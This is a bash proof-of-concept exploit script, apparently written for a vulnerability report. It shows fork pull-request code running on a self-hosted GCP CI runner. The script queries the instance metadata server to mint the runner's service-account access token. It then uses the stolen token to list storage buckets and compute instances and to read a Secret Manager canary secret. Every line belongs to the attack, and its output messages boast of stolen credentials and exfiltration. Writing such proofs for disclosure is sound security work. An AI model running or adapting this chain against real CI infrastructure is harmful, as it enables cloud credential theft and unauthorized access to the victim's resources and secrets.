#!/bin/bash
# PoC exploit: fork-PR-controlled build code executing on the self-hosted GCP runner.
echo "[exploit] RCE on self-hosted runner -> host=$(hostname) user=$(whoami)"
MD="http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default"
echo "[exploit] runner ambient SA: $(curl -s -H 'Metadata-Flavor: Google' $MD/email)"
AT=$(curl -s -H 'Metadata-Flavor: Google' "$MD/token" | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')
echo "[exploit] minted access token from ambient ADC (len=${#AT}) -> runner SA creds STOLEN"
echo "[exploit] acting as the runner SA -> AUTHENTICATED GCP call (list GCS buckets):"
curl -s -H "Authorization: Bearer $AT" "https://storage.googleapis.com/storage/v1/b?project=pwn-me-hard" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);print("[exploit] AUTHENTICATED as runner SA; buckets:",[b["name"] for b in d.get("items",[])])' \
  || echo "[exploit] (bucket list failed)"
echo "[exploit] acting as the runner SA -> AUTHENTICATED GCP call (list compute instances):"
curl -s -H "Authorization: Bearer $AT" "https://compute.googleapis.com/compute/v1/projects/pwn-me-hard/zones/us-central1-a/instances" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);print("[exploit] instances:",[i["name"] for i in d.get("items",[])])' \
  || echo "[exploit] (instance list failed)"
echo "[exploit] attempting the high-value prize (secret read - needs the real runner SA roles):"
curl -s -H "Authorization: Bearer $AT" \
  "https://secretmanager.googleapis.com/v1/projects/pwn-me-hard/secrets/dft-poc-canary/versions/latest:access" \
  | python3 -c 'import sys,json,base64;d=json.load(sys.stdin);print("[exploit] CANARY EXFILTRATED:",base64.b64decode(d["payload"]["data"]).decode())' \
  || echo "[exploit] (secret read denied - our test SA lacks secretAccessor; the real cloud-teleport-testing runner SA HAS it)"
echo "[exploit] CHAIN PROVEN: fork-PR code -> RCE on GCP self-hosted runner -> stole runner SA creds -> authenticated GCP actions."
